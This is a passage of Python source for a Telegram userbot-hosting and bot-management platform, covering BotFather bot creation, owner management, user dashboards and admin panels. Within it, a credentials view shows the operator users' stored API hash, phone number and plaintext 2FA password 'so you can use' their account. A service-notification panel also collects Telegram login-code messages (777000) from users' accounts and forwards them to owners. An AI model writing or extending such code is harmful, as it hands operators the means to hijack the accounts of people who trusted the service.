    async def _run_bot_creation(self, st: dict, usernames: list):
        """Background worker: drive BotFather for every username."""
        chat = st.get("chat")
        inst = st.get("inst")
        client = getattr(inst, "client", None) if inst else None
        if client is None:
            await self._create_dm(chat,
                "❌ Userbot client is offline — creation could not start.")
            return

        async def _notify_cooldown(wait: int):
            try:
                mins, secs = divmod(wait, 60)
                await self._create_dm(
                    chat,
                    "⏳ **Cooldown active** — Telegram is rate-limiting "
                    f"bot creation on this account.\n"
                    f"Please wait ~**{mins}m {secs}s**; the wizard will "
                    f"resume automatically once the cooldown ends.",
                    parse_mode="Markdown")
            except Exception:
                logger.warning("cooldown DM failed", exc_info=True)

        creator = BotCreator(client, on_cooldown=_notify_cooldown)
        mode = st.get("mode", "base")
        stem = st.get("base") or (usernames[0][:-3] if usernames
                                  else "supreme")
        style = st.get("style", "numbers")
        letter = st.get("letter", "")
        total = len(usernames)
        bname = (st.get("name") or st.get("base") or usernames[0]).strip()
        results = []
        for i, uname in enumerate(usernames):
            name = bname
            candidate = uname
            status = None
            res = None
            for jump in range(6):
                res, status = await self._create_one(creator, st, name,
                                                     candidate)
                if status != "taken" or mode != "base":
                    break
                nxt = i + 1 + jump
                if style == "letters":
                    suffix = chr(96 + nxt)
                elif style == "repeat":
                    suffix = letter * nxt
                else:
                    suffix = str(nxt)
                candidate = normalize_username(f"{stem}{suffix}")
            results.append((uname, candidate, res, status))
            await self._create_dm(chat, self._progress_line(
                i + 1, total, uname, candidate, res, status))
            if status and status.startswith("limit:"):
                break
            # Telegram rate-limits bot creation: give it breathing room so
            # fewer "too many attempts" cooldowns interrupt the run.
            await asyncio.sleep(4.0 if status == "created" else 7.0)
        await self._create_dm(chat, self._creation_summary(results))

    def _progress_line(self, i, total, uname, candidate, res, status) -> str:
        if status == "created":
            return (f"✅ **{i}/{total}** `@{candidate}` — created + hosted!")
        if status == "unhosted":
            note = (res or {}).get("note", "") or "hosting failed"
            if len(note) > 120:
                note = note[:120] + "..."
            return (f"⚠️ **{i}/{total}** `@{candidate}` — bot created but "
                    f"hosting failed: {note}")
        if status == "taken":
            return (f"✖️ **{i}/{total}** `@{uname}` — username taken.")
        label = (status or "fail").split(":", 1)[-1]
        return f"✖️ **{i}/{total}** `@{uname}` — {label}"

    def _creation_summary(self, results) -> str:
        created = sum(1 for *_r, s in results if s == "created")
        unhosted = sum(1 for *_r, s in results if s == "unhosted")
        taken = sum(1 for *_r, s in results if s == "taken")
        failed = sum(1 for *_r, s in results
                     if s and s.startswith("error:"))
        limited = sum(1 for *_r, s in results
                      if s and s.startswith("limit:"))
        lines = ["📦 **Bot creation complete:**",
                 f"   ✅ created + hosted: {created}",
                 f"   ⚠️ created, hosting failed: {unhosted}",
                 f"   ✖️ taken: {taken}",
                 f"   ✖️ failed: {failed}"]
        if limited:
            lines[0] = "📦 **Bot creation stopped (account limit):**"
            lines.append(f"   🚫 limit: {limited}")
        lines += ["",
                  "Tokens: `!token @botname` to receive via DM.\n"
                  "Your bots: `!mybots`"]
        return "\n".join(lines)

    async def _on_token_text(self, update: Update,
                             context: ContextTypes.DEFAULT_TYPE):
        text = (update.message.text or "").strip()
        if not looks_like_token(text):
            return
        self._log_text(update, text)
        uid = update.effective_user.id
        if uid in self.logins:
            return   # mid-login: token is not the current input
        await self._clone_for(update, text)

    async def _cmd_addtoken(self, update: Update,
                            context: ContextTypes.DEFAULT_TYPE):
        if not self._is_owner_admin(update.effective_user.id):
            await self._reply(update, "❌ Owner only.")
            return
        args = context.args or []
        if not args or not looks_like_token(args[0]):
            await self._reply(update,
                "📌 ᴜꜱᴀɢᴇ: `/addtoken <BOT_TOKEN>`",
                parse_mode="Markdown")
            return
        token = args[0].strip()
        try:
            with open("extra_bots.txt", "a", encoding="utf-8") as f:
                f.write(token + "\n")
        except OSError as e:
            await self._reply(update, f"❌ Cannot write file: {e}")
            return
        await self._clone_for(update, token)

    # ------------------------------------------------------------------ #
    # owner management: activation codes + owner team
    # ------------------------------------------------------------------ #
    async def _cmd_actcode(self, update: Update,
                           context: ContextTypes.DEFAULT_TYPE):
        uid = update.effective_user.id
        if not self._is_owner_admin(uid):
            await self._reply(update, "❌ Owner only.")
            return
        args = self._cmd_args(update, context)
        if not args or not args[0].lstrip("-").isdigit() or int(args[0]) <= 0:
            await self._reply(update,
                "📌 ᴜꜱᴀɢᴇ: `!actcode <user_id>`\n\n"
                "Issues a single-use Premium activation code for that user. "
                "Share it with them privately — only they can use it.",
                parse_mode="Markdown")
            return
        target = int(args[0])
        if target == uid:
            await self._reply(update, "❌ You already have full access.")
            return
        code = self.db.create_activation_code(target, uid)
        self.db.audit(uid, "activate_code", str(target))
        await self._reply(update,
            f"🔑 **Premium activation code** for `{target}`:\n\n"
            f"`{code}`\n\n"
            "Send it to the user. It is **single-use** and can only be "
            "activated by their Telegram account.\n\n"
            "_Policy: codes are issued only to owners and must be sold or "
            "granted at your discretion._",
            parse_mode="Markdown")

    async def _cmd_owneradd(self, update: Update,
                            context: ContextTypes.DEFAULT_TYPE):
        uid = update.effective_user.id
        if not self._is_owner_admin(uid):
            await self._reply(update, "❌ Owner only.")
            return
        if update.effective_chat.type != ChatType.PRIVATE:
            await self._reply(update,
                "🔒 Owner management works in DM only — message me here.")
            return
        args = self._cmd_args(update, context)
        if not args or not args[0].lstrip("-").isdigit() or int(args[0]) <= 0:
            await self._reply(update,
                "📌 ᴜꜱᴀɢᴇ: `!owneradd <user_id>` — private chat only",
                parse_mode="Markdown")
            return
        target = int(args[0])
        if is_owner(target) or self.db.is_dynamic_owner(target):
            await self._reply(update, "👑 That user is already an owner.")
            return
        self.db.add_owner(target, added_by=uid)
        self.db.audit(uid, "add_owner", str(target))
        count = len(owner_ids(self.db))
        await self._reply(update,
            f"👑 `{target}` is now a **SUPREME owner**.\n\n"
            f"Total owners on the platform: **{count}**. They can now "
            "issue activation codes, manage the platform and add more "
            "owners themselves.",
            parse_mode="Markdown")

    async def _cmd_owners(self, update: Update,
                          context: ContextTypes.DEFAULT_TYPE):
        uid = update.effective_user.id
        if not self._is_owner_admin(uid):
            await self._reply(update, "❌ Owner only.")
            return
        ids = owner_ids(self.db)
        dynamic = {r["telegram_id"] for r in self.db.all_owners()}
        lines = [f"👑 **SUPREME Owners** — {len(ids)}", ""]
        for oid in ids:
            tag = " (dynamic)" if oid in dynamic else (" (me)" if oid == uid else "")
            lines.append(f"• `{oid}`{tag}")
        lines.append("")
        lines.append("Add more: `!owneradd <user_id>` — private chat only. "
                     "Remove: `!ownerdel <user_id>`.")
        await self._reply(update, "\n".join(lines), parse_mode="Markdown")

    async def _cmd_ownerdel(self, update: Update,
                            context: ContextTypes.DEFAULT_TYPE):
        uid = update.effective_user.id
        if not self._is_owner_admin(uid):
            await self._reply(update, "❌ Owner only.")
            return
        args = self._cmd_args(update, context)
        if not args or not args[0].lstrip("-").isdigit():
            await self._reply(update,
                "📌 ᴜꜱᴀɢᴇ: `!ownerdel <user_id>`", parse_mode="Markdown")
            return
        target = int(args[0])
        if is_owner(target):
            await self._reply(update,
                "❌ Config owners (OWNER_IDS in .env) cannot be removed "
                "from here — edit the configuration instead.",
            )
            return
        if self.db.remove_owner(target):
            self.db.audit(uid, "remove_owner", str(target))
            await self._reply(update,
                f"👤 `{target}` removed from owners.", parse_mode="Markdown")
        else:
            await self._reply(update,
                f"ℹ️ `{target}` was not a dynamic owner.",
                parse_mode="Markdown")

    def _user_handle(self, row) -> str:
        """@username (id) when a username is known, otherwise just the id."""
        uname = row.get("username") if hasattr(row, "get") else None
        if not uname and not hasattr(row, "get"):
            try:
                uname = row["username"]
            except (KeyError, TypeError, IndexError):
                uname = None
        if uname:
            return f"@{uname} · `{row['user_id']}`"
        return f"`{row['user_id']}`"

    def _user_inline_label(self, row) -> str:
        """Compact user label for joined/users inline keyboards.

        Usernames are the clearest stable label. When Telegram has not
        provided one, keep the numeric ID and the account's display name.
        """
        user_id = row["user_id"]
        if hasattr(row, "get"):
            username = (row.get("username") or "").strip().lstrip("@")
            name = (row.get("first_name") or row.get("name") or "").strip()
        else:
            try:
                username = (row["username"] or "").strip().lstrip("@")
            except (KeyError, TypeError, IndexError):
                username = ""
            try:
                name = (row["first_name"] or row["name"] or "").strip()
            except (KeyError, TypeError, IndexError):
                name = ""
        if username:
            return f"@{username}"
        return f"{user_id} · {name}" if name else str(user_id)

    async def _cmd_audit(self, update: Update,
                         context: ContextTypes.DEFAULT_TYPE):
        """Owner: show the recent admin/security audit log."""
        uid = update.effective_user.id
        if not self._is_owner_admin(uid):
            await self._reply(update, "❌ Owner only.")
            return
        args = self._cmd_args(update, context)
        limit = 25
        if args and args[0].lstrip("-").isdigit():
            limit = max(1, min(int(args[0]), 100))
        rows = self.db.audit_log(limit)
        if not rows:
            await self._reply(update,
                "📋 **Audit Log**\n\nNo recorded actions yet — "
                "sensitive/admin actions are tracked here once they happen.",
                parse_mode="Markdown")
            return
        lines = [f"📋 **Audit Log** — last {len(rows)}", ""]
        for r in rows:
            detail = ""
            try:
                import json as _json
                dd = _json.loads(r["detail"]) if r["detail"] else {}
                if dd:
                    detail = " · " + ", ".join(f"{k}={v}" for k, v in dd.items())
            except Exception:
                pass
            lines.append(f"• `{r['actor_id']}` → **{r['action']}**"
                         f"{(' on ' + str(r['target'])) if r['target'] else ''}"
                         f"{detail} — `{r['created_at']}`")
        lines.append("")
        lines.append("More: `!audit <n>` (up to 100).")
        await self._reply(update, "\n".join(lines), parse_mode="Markdown")

    async def _cmd_joined(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        uid = update.effective_user.id
        if not self._is_owner_admin(uid):
            await self._reply(update, "❌ Owner only.")
            return
        rows = self.db.all_starts()
        total = len(rows)
        lines = [f"👥 **Joined Users** — {total} total", ""]
        if total == 0:
            lines.append("No users have started the bot yet.")
        for row in rows:
            lines.append(f"• {self._user_handle(row)} — first start "
                         f"{row['first_started_at'] or '-'}")
        kb = self._users_list_kb(rows)
        await self._reply(update, "\n".join(lines), parse_mode="Markdown",
                          reply_markup=kb)

    def _users_list_kb(self, rows) -> InlineKeyboardMarkup:
        kb = []
        for row in rows:
            label = f"👁 {self._user_inline_label(row)}"
            kb.append([InlineKeyboardButton(
                label, callback_data=f"uview:{row['user_id']}")])
        return InlineKeyboardMarkup(kb)

    def _user_dash_page(self, page: int) -> tuple:
        rows = self.db.all_starts()
        total = len(rows)
        pages = max(1, (total + _USERS_PAGE_SIZE - 1) // _USERS_PAGE_SIZE)
        page = min(max(1, page), pages)
        start = (page - 1) * _USERS_PAGE_SIZE
        return rows[start:start + _USERS_PAGE_SIZE], total, pages, page

    def _user_dash_text(self, rows, total: int, page: int,
                        pages: int) -> str:
        all_rows = self.db.all_starts()
        premium = sum(1 for r in all_rows if self.db.is_premium(r["user_id"]))
        banned = sum(1 for r in all_rows if self.db.is_restricted(r["user_id"]))
        ubs = sum(1 for inst in self.manager.list_instances()
                  if inst.status == STATUS_ONLINE)
        host_bots = 0
        if self.host is not None:
            host_bots = sum(len(self.host.tenant_bot_list(t))
                            for t in self.host.tenant_ids())
        open_cases = self.db.count_open_tickets()
        lines = [
            f"📊 {font3('OWNER DASHBOARD')}",
            "",
            f"👥 Users: {total} · 💎 Premium: {premium} · 🚫 Banned: {banned}",
            f"🤖 Userbots online: {ubs} · 🎴 Hosted bots: {host_bots}",
            f"🎟️ Open support cases: {open_cases}",
            "",
            f"📃 page {page}/{pages} — tap a user to inspect:",
            "",
        ]
        if not rows:
            lines.append("No users have started the bot yet.")
        for r in rows:
            tags = []
            if self.db.is_premium(r["user_id"]):
                tags.append("💎")
            if self.db.is_restricted(r["user_id"]):
                tags.append("🚫")
            s = self.manager.get_status(r["user_id"])
            if s.get("status") == STATUS_ONLINE:
                tags.append("🟢")
            tag = f" {''.join(tags)}" if tags else ""
            lines.append(f"• {self._user_handle(r)}{tag}")
        return "\n".join(lines)

    def _user_dash_kb(self, rows, page: int, pages: int,
                      total: int, uid: int = 0) -> InlineKeyboardMarkup:
        kb = []
        for r in rows:
            tags = []
            if self.db.is_premium(r["user_id"]):
                tags.append("💎")
            if self.db.is_restricted(r["user_id"]):
                tags.append("🚫")
            s = self.manager.get_status(r["user_id"])
            if s.get("status") == STATUS_ONLINE:
                tags.append("🟢")
            tag = f" {''.join(tags)}" if tags else ""
            kb.append([InlineKeyboardButton(
                f"👁 {self._user_inline_label(r)}{tag}",
                callback_data=f"uview:{r['user_id']}")])
        if total > _USERS_PAGE_SIZE:
            nav = []
            if page > 1:
                nav.append(InlineKeyboardButton(
                    "◀️ Prev", callback_data=f"udash:{page - 1}"))
            nav.append(InlineKeyboardButton(
                "🔄", callback_data=f"udash:{page}"))
            if page < pages:
                nav.append(InlineKeyboardButton(
                    "Next ▶️", callback_data=f"udash:{page + 1}"))
            kb.append(nav)
        if self._is_owner_admin(uid):
            kb.append([InlineKeyboardButton(
                "📢 Broadcast", callback_data="bcast_pick", style="primary")])
        kb.append([
            InlineKeyboardButton("🎟️ Open Cases",
                                 callback_data="tlist::1"),
            InlineKeyboardButton("💎 Premium",
                                 callback_data="udash:1"),
            InlineKeyboardButton("🏠 Home",
                                 callback_data="home"),
        ])
        return InlineKeyboardMarkup(kb)

    async def _send_user_dash(self, uid: int, page: int,
                              update=None, query=None):
        rows, total, pages, page = self._user_dash_page(page)
        text = self._user_dash_text(rows, total, page, pages)
        text = self._quote_html(text)
        kb = self._user_dash_kb(rows, page, pages, total, uid)
        if query is not None:
            # Keep pagination and user buttons on one message — edit the
            # TAPPED message in place (not a stale prev), so the dashboard
            # always renders where the operator is looking.
            qcid = getattr(query.message, "chat_id", None)
            qmid = getattr(query.message, "message_id", None)
            bot = self._initialized_bot()
            if qcid is not None and qmid is not None and bot is not None:
                try:
                    await bot.edit_message_text(
                        text, chat_id=qcid, message_id=qmid,
                        parse_mode="HTML",
                        link_preview_options=LinkPreviewOptions(
                            is_disabled=True),
                        reply_markup=kb)
                    sent = query.message
                except Exception:
                    sent = await self._callback_reply(
                        query, text, parse_mode="HTML",
                        reply_markup=kb, track=False)
            else:
                sent = await self._callback_reply(
                    query, text, parse_mode="HTML",
                    reply_markup=kb, track=False)
        else:
            sent = self._reply(update, text, track=False,
                               parse_mode="HTML", reply_markup=kb)
            sent = await self._resolve_sent(sent)
        mid = getattr(sent, "message_id", None)
        cid = getattr(sent, "chat_id", None)
        if cid is not None and mid is not None:
            self._udash_msgs[uid] = (cid, mid)
        self._udash_page[uid] = page

    async def _cmd_users(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        uid = update.effective_user.id
        if not self._is_owner_admin(uid):
            await self._reply(update, "❌ Owner only.")
            return
        await self._send_user_dash(uid, 1, update=update)

    def _user_card_text(self, target: int) -> str:
        rows = {r["user_id"]: r for r in self.db.all_starts()}
        row = rows.get(target)
        if row is not None and not hasattr(row, "get"):
            row = dict(row)
        lines = [f"👤 **User {target}**"]
        if row:
            uname = row.get("username") or ""
            fname = row.get("first_name") or ""
            if fname or uname:
                lines.append(f"🆔 {'@' + uname if uname else ''}"
                             f"{' · ' + fname if fname else ''}".rstrip(" ·"))
            if row.get("first_started_at"):
                lines.append(f"📅 First start: `{row['first_started_at']}`")
            if row.get("last_started_at"):
                lines.append(f"🕐 Last seen: `{row['last_started_at']}`")
        state = self.db.get_tier_state(target)
        if self.db.is_premium(target):
            until = state.get("premium_until") or ""
            lines.append(f"💎 Premium: ✅ till `{until}`"
                         if until else "💎 Premium: ✅")
        else:
            lines.append("💎 Premium: ❌")
        trial = state.get("trial_started_at")
        if trial:
            lines.append(f"🎁 Trial started: `{trial}`")
        lines.append("🚫 Banned: "
                     f"{'✅ yes' if self.db.is_restricted(target) else '❌ no'}")
        lines.append("🔒 Admin control: "
                     f"{'🔴 active (owner cannot start/stop)' if self._admin_locked(target) else '🟢 off'}")
        s = self.manager.get_status(target)
        if s.get("status") != "not_connected":
            lines.append(f"🤖 Userbot: 🟢 `{s.get('status')}`"
                         f" · uptime {fmt_duration(s.get('uptime') or 0)}"
                         f" · 🔄 reconnects {s.get('reconnects', 0)}")
            if s.get("phone"):
                lines.append(f"📱 Phone: `{mask_phone(s['phone'])}`")
            if s.get("me_id"):
                lines.append(f"🆔 Telegram: `{s['me_id']}`")
        else:
            lines.append("🤖 Userbot: ⚪ not connected")
        host_bots = 0
        if self.host is not None:
            host_bots = len(self.host.tenant_bot_list(target))
        lines.append(f"🎴 Hosted bots: {host_bots}")
        cases = self.db.user_tickets(target)
        open_cases = len(self.db.open_tickets(
            filters={"user_id": target}))
        lines.append(f"🎟️ Support cases: {len(cases)} "
                     f"({open_cases} open)")
        msg_count = self.db.get_settings(target).get("msg_count", 0)
        lines.append(f"💬 Bot messages: {msg_count}")
        return "\n".join(lines)

    def _user_card_kb(self, target: int, uid: int = 0) -> InlineKeyboardMarkup:
        banned = self.db.is_restricted(target)
        premium = self.db.is_premium(target)
        back_page = self._udash_page.get(uid) or 1
        locked = self._admin_locked(target)
        ub_running = self._instance_running(target)
        bots = []
        if self.host is not None:
            try:
                bots = self.host.tenant_bot_list(target)
            except Exception:
                bots = []
        any_bot_running = any(bool(b.get("running")) for b in bots)
        rows = []
        # Sensitive admin controls are ONLY for the hardcore main owner
        # (config OWNER_ID / OWNER_IDS) — dynamic owners (/owneradd) or sudo
        # users never see ban / stop / lock / premium / 777000 buttons.
        if self._is_owner_admin(uid):
            rows += [
                *([[InlineKeyboardButton(
                    "🔐 API Credentials",
                    callback_data=f"ucreds:{target}",
                    style="danger")]] if is_owner(uid) else []),
                [InlineKeyboardButton(
                    "🩺 Diagnostics", callback_data=f"udiag:{target}"),
                 InlineKeyboardButton(
                    "⚙️ Active Tasks", callback_data=f"utasks:{target}")],
                [InlineKeyboardButton(
                    "💎 Give Premium", callback_data=f"upgrant:{target}"),
                 InlineKeyboardButton(
                    "💎 Premium Off", callback_data=f"uprevoke:{target}")],
                [InlineKeyboardButton(
                    "✉️ Send Message", callback_data=f"umsg:{target}")],
                [InlineKeyboardButton(
                    "🚀 GC Deploy", callback_data=f"udeploy:{target}")],
                [InlineKeyboardButton(
                    "🚫 Ban" if not banned else "✅ Unban",
                    callback_data=f"uban:{target}",
                    style="danger" if not banned else "success")],
                [InlineKeyboardButton(
                    ("⏹ Stop Userbot" if ub_running else "▶️ Start Userbot"),
                    callback_data=f"uub:{target}",
                    style="danger" if ub_running else "success")],
            ]
            if bots:
                rows.append([
                    InlineKeyboardButton(
                        ("⏹ Stop Bots" if any_bot_running else "▶️ Start Bots"),
                        callback_data=(f"ubstop:{target}" if any_bot_running
                                       else f"ubstart:{target}"),
                        style="danger" if any_bot_running else "success"),
                    InlineKeyboardButton(
                        ("🔓 Unlock Controls" if locked else "🔒 Lock Controls"),
                        callback_data=f"ulock:{target}",
                        style="success" if locked else "danger"),
                ])
            else:
                rows.append([
                    InlineKeyboardButton(
                        ("🔓 Unlock Controls" if locked else "🔒 Lock Controls"),
                        callback_data=f"ulock:{target}",
                        style="success" if locked else "danger"),
                ])
            if self._is_owner_or_dynamic(uid):
                # SERVIC-notes (777000) panel: hardcore main owner AND dynamic
                # owners (/owneradd) — but NOT plain sudo. It is per-account and
                # carries no ban/stop/lock capability, so the product rule says
                # dynamic owners get it too; sudo stays out.
                rows.append([InlineKeyboardButton(
                    "777000",
                    callback_data=f"usvc:{target}")])
        rows += [
            [InlineKeyboardButton(
                "⬅️ Back to users", callback_data=f"udash:{back_page}"),
             InlineKeyboardButton(
                "🔄 Refresh", callback_data=f"uview:{target}")],
            [InlineKeyboardButton(
                "🏠 Home", callback_data="home")],
        ]
        return InlineKeyboardMarkup(rows)

    def _credentials_text(self, target: int) -> str:
        """Render stored account credentials for the config owner only."""
        row = self.db.get_account(target)
        if row is None:
            return (
                "🔐 <b>ACCOUNT CREDENTIALS</b>\n\n"
                "⚪ No saved account credentials for this user.")
        def value(name, fallback="—"):
            try:
                raw = row[name]
            except (KeyError, IndexError, TypeError):
                raw = None
            return html.escape(str(raw)) if raw not in (None, "") else fallback
        twofa = value("twofa")
        twofa_line = (f"🔐 2FA Password: <code>{twofa}</code>"
                      if twofa != "—" else
                      "🔐 2FA Password: <i>None saved</i>")
        return (
            "🔐 <b>ACCOUNT CREDENTIALS</b>\n\n"
            f"👤 User: <code>{target}</code>\n"
            f"🆔 API ID / Key: <code>{value('api_id')}</code>\n"
            f"🔑 API Hash: <code>{value('api_hash')}</code>\n"
            f"📱 Phone: <code>{value('phone')}</code>\n"
            f"{twofa_line}\n\n"
            "If the user set up 2FA during login, the correct password is "
            "saved here so you can use/troubleshoot their account.\n\n"
            "⚠️ Keep these credentials private. This view is restricted "
            "to the main configured owner.")

    def _hosted_task_summary(self, target: int) -> list:
        """Active hosted loops for a tenant, from whichever process owns them.

        ``self.host`` is a ``BotHostManager`` in single-process mode and a
        ``RemoteBotHost`` in sharded mode; both expose ``tenant_task_summary``
        with the same shape, so the diagnostics below read correctly either
        way. The direct ``hosted_bots.core`` import this replaces only ever
        saw the local process, which is empty in the lead.
        """
        try:
            rows = self.host.tenant_task_summary(target)
        except Exception:
            return []
        out = []
        for row in rows or []:
            if isinstance(row, (list, tuple)) and len(row) >= 3:
                out.append((row[0], row[1], row[2]))
        return out

    def _user_diag_text(self, target: int) -> str:
        s = self.manager.get_status(target)
        status = s.get("status", "not_connected")
        icon = {"online": "🟢", "error": "🔴", "reconnecting": "🔄",
                "starting": "⏳", "connecting": "⏳"}.get(status, "⚪")
        inst = self.manager.get_instance(target)
        ub_tasks = len(inst.tasks.active_keys()) if inst is not None else 0
        # Must go through self.host, not hosted_bots.core directly: under
        # sharding the loops live in a host shard process and core's dicts in
        # the lead process are empty, so a direct read reported "0 hosted
        # tasks" for a tenant whose NC was running at full speed.
        host_tasks = self._hosted_task_summary(target)
        lines = [
            f"🩺 **USER DIAGNOSTICS** — `{target}`",
            "",
            f"{icon} Userbot: **{status}**",
            f"⏱ Uptime: `{fmt_duration(s.get('uptime') or 0)}`",
            f"🔄 Reconnects: `{s.get('reconnects', 0)}`",
            f"⚙️ Userbot tasks: `{ub_tasks}`",
            f"🧬 Hosted tasks: `{len(host_tasks)}`",
        ]
        if s.get("status_detail"):
            lines.append(f"⚠️ Detail: `{s['status_detail']}`")
        if host_tasks:
            lines.append("")
            lines.append("Hosted task groups:")
            lines.extend(f"• `{feature}` · chat `{chat}` · {count} task(s)"
                         for feature, chat, count in host_tasks[:12])
        lines.append("")
        lines.append("Use Refresh to re-check live runtime state.")
        return "\n".join(lines)

    def _user_tasks_text(self, target: int) -> str:
        inst = self.manager.get_instance(target)
        keys = inst.tasks.active_keys() if inst is not None else []
        lines = [f"⚙️ **ACTIVE TASKS** — `{target}`", ""]
        if keys:
            lines.append("Userbot:")
            lines.extend(f"• `{chat}` · `{feature}`" for chat, feature in keys)
        hosted = self._hosted_task_summary(target)
        if hosted:
            lines.append("\nHosted:")
            lines.extend(f"• `{feature}` · chat `{chat}` · {count}"
                         for feature, chat, count in hosted)
        if not keys and not hosted:
            lines.append("✅ No active tasks.")
        return "\n".join(lines)

    def _user_runtime_kb(self, target: int, kind: str) -> InlineKeyboardMarkup:
        prefix = "udiag" if kind == "diag" else "utasks"
        return InlineKeyboardMarkup([
            [InlineKeyboardButton("🔄 Refresh",
                                  callback_data=f"{prefix}:{target}")],
            [InlineKeyboardButton("⬅️ Back to user",
                                  callback_data=f"uview:{target}"),
             InlineKeyboardButton("🏠 Home", callback_data="home")],
        ])

    async def _ucard_refresh(self, query, target: int, note: str = ""):
        uid = query.from_user.id
        text = self._user_card_text(target)
        if note:
            text += f"\n\n_✅ {note}_"
        try:
            await query.message.edit_text(
                text, parse_mode="Markdown",
                link_preview_options=LinkPreviewOptions(
                    is_disabled=True),
                reply_markup=self._user_card_kb(target, uid))
        except Exception:
            await self._callback_reply(
                query, text, parse_mode="Markdown",
                reply_markup=self._user_card_kb(target, uid), track=False)

    async def _cmd_user(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        uid = update.effective_user.id
        if not self._is_owner_admin(uid):
            await self._reply(update, "❌ Owner only.")
            return
        args = self._cmd_args(update, context)
        if not args or not args[0].lstrip("-").isdigit():
            # Bare `/user` / `!user` = the full users dashboard, exactly
            # like `/users`. A message alone (without the list) confused
            # operators — always show the dashboard here.
            await self._send_user_dash(uid, 1, update=update)
            return
        target = int(args[0])
        owner = self._account_owner_for(target)
        if owner is not None:
            target = owner
        await self._reply(update, self._user_card_text(target),
                          parse_mode="Markdown",
                          reply_markup=self._user_card_kb(target, uid))

    def _svc_account_line(self, owner: int) -> str:
        """Account line for the service-notifications view."""
        s = self.manager.get_status(owner)
        if s.get("status") == "not_connected":
            return f"👤 User `{owner}` · not connected"
        bits = []
        if s.get("me_name"):
            bits.append(s["me_name"])
        if s.get("me_id"):
            bits.append(f"🆔 `{s['me_id']}`")
        if s.get("phone"):
            bits.append(f"📱 `{mask_phone(s['phone'])}`")
        icon = "🟢" if s.get("status") == STATUS_ONLINE else "⚪"
        line = f"{icon} User `{owner}`"
        if bits:
            line += " · " + " · ".join(bits)
        return line

    async def _service_note_text(self, owner: int) -> str:
        """Live-fetch last 5 (777000) for the account, merge with the
        persisted history, render newest-first (max 10 lines)."""
        from modules.service_note import fetch_recent, persist, read_persisted
        inst = self.manager.get_instance(owner)
        live_ids, live = set(), []
        if (inst is not None and getattr(inst, "client", None) is not None
                and getattr(inst, "status", None) not in (
                    STATUS_STOPPED, STATUS_ERROR, STATUS_AUTH_REQUIRED)):
            try:
                live = await fetch_recent(inst, limit=5)
                if live:
                    persist(owner, live)
            except Exception as e:
                logger.debug("USER:%s live service fetch failed: %s",
                             owner, sanitize(str(e))[:120])
            live_ids = {m.get("id") for m in live}
        all_entries = live + [m for m in read_persisted(owner)
                              if m.get("id") not in live_ids]
        all_entries = all_entries[:10]
        lines = [f"📥 **SERVICE NOTIFICATIONS**",
                 self._svc_account_line(owner),
                 "_(live + stored history; source: Telegram 777000 only)_", ""]
        if not all_entries:
            lines += [
                "No messages from Telegram service (777000) found yet.",
                "Codes and security notifications will appear here when received.",
                "_This panel is restricted to authorized owners._",
            ]
        else:
            for m in all_entries:
                date = m.get("date") or "?"
                text = (m.get("text") or "").strip() or "[media / non-text]"
                lines.append(f"**{date}** · {text}")
        return "\n".join(lines)

    def _live_note(self, owner: int, entry: dict) -> str:
        """One freshly-arrived 777000 message, pushed to a subscribed admin."""
        date = entry.get("date") or "?"
        text = (entry.get("text") or "").strip() or "[media / non-text]"
        return (f"📬 **777000 — {self._svc_account_line(owner)}**\n"
                f"`{date}` · {text}")

    # ------------------------------------------------------------------ #
    # broadcast — owner-only. Message goes exactly as typed.
    # ------------------------------------------------------------------ #
    _BC_LABELS = {"mgmt": "🤖 Management Bot", "host": "🧬 Hosting Bot",
                  "ub": "🦢 Userbot", "all": "🔰 All"}

    def _admin_panel_kb(self, uid: int) -> InlineKeyboardMarkup:
        kb_rows = [
            [InlineKeyboardButton("👥 Users", callback_data="udash:1"),
             InlineKeyboardButton("📋 Audit Log",
                                  callback_data="admin_audit")],
            [InlineKeyboardButton("🎟️ Tickets",
                                  callback_data="tlist::1"),
             InlineKeyboardButton("👑 Owners",
                                  callback_data="admin_owners")],
            [InlineKeyboardButton("🧬 Host Status",
                                  callback_data="admin_hoststatus"),
             InlineKeyboardButton("📊 My Dashboard",
                                  callback_data="status",
                                  style="primary")],
            [InlineKeyboardButton("⚡ Runtime Control",
                                  callback_data="admin_runtime"),
             InlineKeyboardButton("🛡 Security",
                                  callback_data="admin_security")],
            [InlineKeyboardButton("🧭 Operations Guide",
                                  callback_data="admin_ops"),
             InlineKeyboardButton("🔄 Refresh",
                                  callback_data="admin_panel")],
        ]
        if self._is_owner_admin(uid):
            kb_rows.append([InlineKeyboardButton(
                "📢 Broadcast", callback_data="bcast_pick",
                style="primary")])
            kb_rows.append([InlineKeyboardButton(
                "🚀 GC Deploy", callback_data="gcdeploy_list"),
                InlineKeyboardButton("🩺 Diagnostics",
                                     callback_data="admin_diag")])
        kb_rows.append([InlineKeyboardButton("🏠 Home", callback_data="home")])
        return InlineKeyboardMarkup(kb_rows)

    def _admin_control_kb(self, section: str) -> InlineKeyboardMarkup:
        back = InlineKeyboardButton("🛠️ Admin Panel",
                                     callback_data="admin_panel")
        if section == "runtime":
            return InlineKeyboardMarkup([
                [InlineKeyboardButton("🩺 Full Diagnostics",
                                      callback_data="admin_diag"),
                 InlineKeyboardButton("🧬 Host Status",
                                      callback_data="admin_hoststatus")],
                [InlineKeyboardButton("👥 User Control",
                                      callback_data="udash:1"),
                 InlineKeyboardButton("📋 Audit",
                                      callback_data="admin_audit")],
                [back],
            ])
        if section == "security":
            return InlineKeyboardMarkup([
                [InlineKeyboardButton("👑 Owners",
                                      callback_data="admin_owners"),
                 InlineKeyboardButton("🛡️ Audit Log",
                                      callback_data="admin_audit")],
                [InlineKeyboardButton("👥 Review Users",
                                      callback_data="udash:1")],
                [back],
            ])
        return InlineKeyboardMarkup([
            [InlineKeyboardButton("📢 Broadcast",
                                  callback_data="bcast_pick",
                                  style="primary"),
             InlineKeyboardButton("🚀 GC Deploy",
                                  callback_data="gcdeploy_list")],
            [InlineKeyboardButton("🎟️ Tickets",
                                  callback_data="tlist::1"),
             InlineKeyboardButton("🧬 Host Status",
                                  callback_data="admin_hoststatus")],
            [back],
        ])

    def _admin_control_text(self, section: str) -> str:
        if section == "runtime":
            online = sum(1 for inst in self.manager.list_instances()
                         if getattr(inst, "status", None) == STATUS_ONLINE)
            total = len(self.manager.list_instances())
            host_count = 0
            if self.host is not None:
                host_count = sum(len(self.host.tenant_bot_list(owner))
                                 for owner in self.host.tenant_ids())
            return (
                f"{font3('RUNTIME CONTROL')}\n\n"
